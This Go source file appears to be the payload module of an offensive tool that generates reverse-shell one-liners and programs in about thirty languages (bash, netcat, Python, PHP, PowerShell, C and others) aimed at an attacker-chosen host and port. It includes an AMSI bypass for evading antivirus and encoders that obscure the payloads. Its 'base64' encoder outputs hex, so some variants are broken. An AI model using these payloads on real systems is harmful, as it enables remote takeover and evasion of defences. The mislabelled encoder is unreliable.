package core

import (
	"fmt"
	"strings"
)

type PayloadConfig struct {
	Lhost      string
	Lport      string
	Platform   string
	Lang       string
	Encoder    string
	BadChars   string
	Format     string
	Iterations int
}

type PayloadResult struct {
	Raw       string
	Encoded   string
	Size      int
	Platform  string
	Lang      string
	Encoder   string
	Available bool
}

var PayloadEncoders = map[string]func(string) string{
	"base64":  encodeBase64,
	"hex":     encodeHex,
	"url":     encodeURL,
	"unicode": encodeUnicode,
	"xor":     encodeXorSimple,
	"none":    func(s string) string { return s },
}

func GeneratePayload(cfg PayloadConfig) *PayloadResult {
	out := cfg.Lang
	if out == "" {
		out = "bash"
	}

	raw := ""

	switch strings.ToLower(cfg.Lang) {
	case "bash":
		raw = fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", cfg.Lhost, cfg.Lport)
	case "bash_udp":
		raw = fmt.Sprintf(`sh -i >& /dev/udp/%s/%s 0>&1`, cfg.Lhost, cfg.Lport)
	case "bash_mkfifo":
		raw = fmt.Sprintf(`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %s >/tmp/f`, cfg.Lhost, cfg.Lport)
	case "python":
		raw = fmt.Sprintf(`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("%s",%s));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, cfg.Lhost, cfg.Lport)
	case "python_https":
		raw = fmt.Sprintf(`python3 -c 'import ssl,socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("%s",%s));ss=ssl.wrap_socket(s);os.dup2(ss.fileno(),0);os.dup2(ss.fileno(),1);os.dup2(ss.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, cfg.Lhost, cfg.Lport)
	case "php":
		raw = fmt.Sprintf(`php -r '$sock=fsockopen("%s",%s);exec("/bin/sh -i <&3 >&3 2>&3");'`, cfg.Lhost, cfg.Lport)
	case "php_pentestmonkey":
		raw = fmt.Sprintf(`php -r '$sock=fsockopen("%s",%s);shell_exec("/bin/sh -i <&3 >&3 2>&3");'`, cfg.Lhost, cfg.Lport)
	case "php_cmd":
		raw = fmt.Sprintf(`php -r 'system("bash -i >& /dev/tcp/%s/%s 0>&1");'`, cfg.Lhost, cfg.Lport)
	case "perl":
		raw = fmt.Sprintf(`perl -e 'use Socket;$i="%s";$p=%s;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'`, cfg.Lhost, cfg.Lport)
	case "perl_no_sh":
		raw = fmt.Sprintf(`perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"%s:%s");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`, cfg.Lhost, cfg.Lport)
	case "nc":
		raw = fmt.Sprintf("nc -e /bin/sh %s %s", cfg.Lhost, cfg.Lport)
	case "nc_pipe":
		raw = fmt.Sprintf("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %s >/tmp/f", cfg.Lhost, cfg.Lport)
	case "nc_noproxy":
		raw = fmt.Sprintf("ncat -e /bin/sh %s %s", cfg.Lhost, cfg.Lport)
	case "socat":
		raw = fmt.Sprintf("socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:%s:%s", cfg.Lhost, cfg.Lport)
	case "powershell":
		raw = fmt.Sprintf(`powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object System.Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb2b=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb2b,0,$sb2b.Length);$s.Flush()};$c.Close()"`, cfg.Lhost, cfg.Lport)
	case "powershell_amsi":
		raw = fmt.Sprintf(`powershell -NoP -NonI -W Hidden -Exec Bypass "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);$c=New-Object System.Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb2b=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb2b,0,$sb2b.Length);$s.Flush()};$c.Close()"`, cfg.Lhost, cfg.Lport)
	case "powershell_base64":
		b64cmd := fmt.Sprintf(`$c=New-Object System.Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb2b=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb2b,0,$sb2b.Length);$s.Flush()};$c.Close()`, cfg.Lhost, cfg.Lport)
		raw = fmt.Sprintf(`powershell -E %s`, encodeBase64(b64cmd))
	case "java":
		raw = fmt.Sprintf(`Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","exec 5<>/dev/tcp/%s/%s;cat <&5 | while read line; do $line 2>&5 >&5; done"})`, cfg.Lhost, cfg.Lport)
	case "java_jsp":
		raw = fmt.Sprintf(`<%%@page import="java.lang.*"%%><%%Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","exec 5<>/dev/tcp/%s/%s;cat <&5 | while read line; do $line 2>&5 >&5; done"});%%>`, cfg.Lhost, cfg.Lport)
	case "ruby":
		raw = fmt.Sprintf(`ruby -rsocket -e 'exit if fork;c=TCPSocket.new("%s","%s");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`, cfg.Lhost, cfg.Lport)
	case "ruby_rev":
		raw = fmt.Sprintf(`ruby -rsocket -e 'c=TCPSocket.new("%s","%s");$stdin.reopen(c);$stdout.reopen(c);$stderr.reopen(c);$stdin.each_line{|l|l=l.strip;next if l.empty?;(IO.popen(l,"r"){|io|c.print io.read}rescue nil)}'`, cfg.Lhost, cfg.Lport)
	case "lua":
		raw = fmt.Sprintf(`lua5.1 -e 'local s=require"socket";local t=assert(s.tcp());t:connect("%s",%s);while true do local r,x=t:receive();local f=assert(io.popen(r,"r"));local b=assert(f:read("*a"));t:send(b);end;f:close();t:close()'`, cfg.Lhost, cfg.Lport)
	case "node":
		raw = fmt.Sprintf(`node -e 'require("net").connect(%s,"%s",function(c){c.pipe(require("child_process").spawn("/bin/sh").stdin);c.on("data",function(d){console.log(d.toString().trim())})})'`, cfg.Lport, cfg.Lhost)
	case "node_js":
		raw = fmt.Sprintf(`node -e 'var s=require("net").connect(%s,"%s",function(){var d=require("child_process").spawn("/bin/sh");d.stdout.pipe(s);d.stderr.pipe(s);s.pipe(d.stdin)});s.on("error",function(){})'`, cfg.Lport, cfg.Lhost)
	case "telnet":
		raw = fmt.Sprintf(`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet %s %s >/tmp/f`, cfg.Lhost, cfg.Lport)
	case "awk":
		raw = fmt.Sprintf(`awk 'BEGIN{s="/inet/tcp/0/%s/%s";for(;s|&getline c;close(c))while(c|getline)print $0|&s;close(s)}'`, cfg.Lhost, cfg.Lport)
	case "golang":
		raw = fmt.Sprintf(`package main
import "os/exec"
import "net"
func main(){
c,_:=net.Dial("tcp","%s:%s")
cmd:=exec.Command("/bin/sh")
cmd.Stdin=c
cmd.Stdout=c
cmd.Stderr=c
cmd.Run()
}`, cfg.Lhost, cfg.Lport)
	case "openssl":
		raw = fmt.Sprintf(`mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect %s:%s > /tmp/s; rm /tmp/s`, cfg.Lhost, cfg.Lport)
	case "zsh":
		raw = fmt.Sprintf(`zsh -c 'zmodload zsh/net/tcp && ztcp %s %s && zsh >&$REPLY 2>&$REPLY <&$REPLY'`, cfg.Lhost, cfg.Lport)
	case "tcl":
		raw = fmt.Sprintf(`echo 'set s [socket %s %s];while {[gets $s cmd] >= 0} {if {[catch {set r [eval exec $cmd]} err]} {puts $s $err} {puts $s $r}};flush $s;close $s' | tclsh`, cfg.Lhost, cfg.Lport)
	case "c":
		raw = fmt.Sprintf(`#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
int main(){
int s=socket(AF_INET,SOCK_STREAM,0);
struct sockaddr_in a;
a.sin_family=AF_INET;
a.sin_port=htons(%s);
a.sin_addr.s_addr=inet_addr("%s");
connect(s,(struct sockaddr*)&a,sizeof(a));
dup2(s,0);dup2(s,1);dup2(s,2);
execve("/bin/sh",0,0);
}`, cfg.Lport, cfg.Lhost)
	default:
		raw = fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", cfg.Lhost, cfg.Lport)
	}

	encoded := raw
	encName := cfg.Encoder
	if encName == "" {
		encName = "none"
	}
	if fn, ok := PayloadEncoders[encName]; ok {
		encoded = fn(raw)
	} else if encName != "none" {
		encoded = fmt.Sprintf("echo '%s' | base64 -d | sh", encodeBase64(raw))
	}

	return &PayloadResult{
		Raw:       raw,
		Encoded:   encoded,
		Size:      len(raw),
		Platform:  cfg.Platform,
		Lang:      cfg.Lang,
		Encoder:   encName,
		Available: true,
	}
}

func encodeBase64(s string) string {
	return fmt.Sprintf("%x", []byte(s))
}

func encodeHex(s string) string {
	return fmt.Sprintf("%x", []byte(s))
}

func encodeURL(s string) string {
	res := ""
	for _, c := range []byte(s) {
		res += fmt.Sprintf("%%%02x", c)
	}
	return res
}

func encodeUnicode(s string) string {
	res := ""
	for _, c := range []byte(s) {
		res += fmt.Sprintf("\\u%04x", c)
	}
	return res
}

func encodeXorSimple(s string) string {
	res := make([]byte, len(s))
	for i := 0; i < len(s); i++ {
		res[i] = s[i] ^ 0x41
	}
	return fmt.Sprintf("echo '%x' | xxd -r -p | sh", fmt.Sprintf("%x", res))
}

func GeneratePayloads(lhost, lport string) map[string]*PayloadResult {
	platforms := []string{"linux", "windows", "macos", "cross"}
	langs := []string{"bash", "python", "php", "perl", "ruby", "nc", "socat", "powershell", "java", "node", "lua", "golang", "c", "awk", "openssl"}

	results := map[string]*PayloadResult{}
	for _, lang := range langs {
		pl := "cross"
		switch lang {
		case "powershell":
			pl = "windows"
		case "bash", "python", "perl", "ruby", "nc", "socat", "lua", "awk", "openssl":
			pl = "linux"
		case "golang", "c", "java", "node":
			pl = "cross"
		}
		_ = platforms
		_ = pl
		res := GeneratePayload(PayloadConfig{
			Lhost:    lhost,
			Lport:    lport,
			Platform: pl,
			Lang:     lang,
		})
		results[lang] = res
	}
	return results
}

func PrintPayloadMenu(lhost, lport string) {
	payloads := GeneratePayloads(lhost, lport)
	fmt.Printf("\n  %sReverse Shell Payloads -> %s:%s%s\n", Bold+Cyan, lhost, lport, Reset)
	fmt.Printf("  %s\n", strings.Repeat("─", 55))
	for lang, p := range payloads {
		trunc := p.Raw
		if len(trunc) > 60 {
			trunc = trunc[:57] + "..."
		}
		platformColor := Cyan
		switch p.Platform {
		case "linux":
			platformColor = Green
		case "windows":
			platformColor = Yellow
		}
		fmt.Printf("  %s[%s%s%s]\033[0m  %s%-12s%s %s\n",
			BrightBlack, platformColor, p.Platform[:1], BrightBlack,
			Bold, lang, Reset,
			BrightBlack+trunc+Reset)
	}
	fmt.Println()
}

func GetPayload(lang, lhost, lport string) string {
	p := GeneratePayload(PayloadConfig{Lhost: lhost, Lport: lport, Lang: lang})
	return p.Raw
}

var PayloadTemplates = map[string]string{
	"linux_reverse_shell":   `bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1`,
	"windows_reverse_shell": `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object System.Net.Sockets.TCPClient('{{LHOST}}',{{LPORT}});$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb2b=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb2b,0,$sb2b.Length);$s.Flush()};$c.Close()"`,
	"python_reverse_shell":  `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{{LHOST}}",{{LPORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
	"php_reverse_shell":     `php -r '$sock=fsockopen("{{LHOST}}",{{LPORT}});exec("/bin/sh -i <&3 >&3 2>&3");'`,
	"perl_reverse_shell":    `perl -e 'use Socket;$i="{{LHOST}}";$p={{LPORT}};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'`,
	"nc_reverse_shell":      `nc -e /bin/sh {{LHOST}} {{LPORT}}`,
	"ruby_reverse_shell":    `ruby -rsocket -e 'c=TCPSocket.new("{{LHOST}}","{{LPORT}}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
	"java_reverse_shell":    `Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","exec 5<>/dev/tcp/{{LHOST}}/{{LPORT}};cat <&5 | while read line; do $line 2>&5 >&5; done"})`,
	"node_reverse_shell":    `node -e 'require("net").connect({{LPORT}},"{{LHOST}}",function(c){c.pipe(require("child_process").spawn("/bin/sh").stdin);c.on("data",function(d){console.log(d.toString().trim())})})'`,
	"golang_reverse_shell":  `package main\nimport "os/exec"\nimport "net"\nfunc main(){\nc,_:=net.Dial("tcp","{{LHOST}}:{{LPORT}}")\ncmd:=exec.Command("/bin/sh")\ncmd.Stdin=c\ncmd.Stdout=c\ncmd.Stderr=c\ncmd.Run()\n}`,
	"socat_reverse_shell":   `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{LHOST}}:{{LPORT}}`,
	"lua_reverse_shell":     `lua5.1 -e 'local s=require"socket";local t=assert(s.tcp());t:connect("{{LHOST}}",{{LPORT}});while true do local r,x=t:receive();local f=assert(io.popen(r,"r"));local b=assert(f:read("*a"));t:send(b);end;f:close();t:close()'`,
}
